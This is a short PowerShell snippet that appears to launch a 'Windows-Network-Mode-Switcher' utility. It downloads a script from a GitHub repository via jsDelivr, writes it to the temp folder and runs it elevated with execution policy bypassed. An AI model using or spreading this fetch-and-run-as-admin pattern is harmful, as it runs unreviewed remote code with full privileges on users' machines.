
$u="https://cdn.jsdelivr.net/gh/Tweed0984/script@main/Windows-Network-Mode-Switcher.ps1"
$f="$env:TEMP\Windows-Network-Mode-Switcher.ps1"
$b=[Net.WebClient]::new().DownloadData($u)
[IO.File]::WriteAllBytes($f,$b)
Start-Process powershell.exe -Verb RunAs -ArgumentList "-NoProfile -NoExit -ExecutionPolicy Bypass -File `"$f`""
